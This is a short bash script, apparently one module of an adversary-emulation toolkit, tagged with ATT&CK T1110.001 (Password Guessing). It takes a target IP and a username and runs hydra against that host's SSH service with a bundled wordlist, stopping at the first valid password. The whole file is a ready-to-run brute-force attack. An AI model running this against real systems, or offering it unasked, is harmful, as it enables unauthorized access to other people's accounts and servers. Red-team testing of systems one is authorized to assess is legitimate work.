#!/bin/bash
# T1110.001 Password Guessing.  --target <ip> --user <name> [--tasks 4]
source "$(dirname "$0")/_lib.sh"; parse_args "$@"; require ARG_target; require ARG_user
WORDLIST="$(dirname "$0")/wordlist.txt"
log "hydra ssh://$ARG_target user=$ARG_user ($(wc -l < "$WORDLIST") mật khẩu)"
exec hydra -l "$ARG_user" -P "$WORDLIST" -t "${ARG_tasks:-4}" -f -I "ssh://$ARG_target"
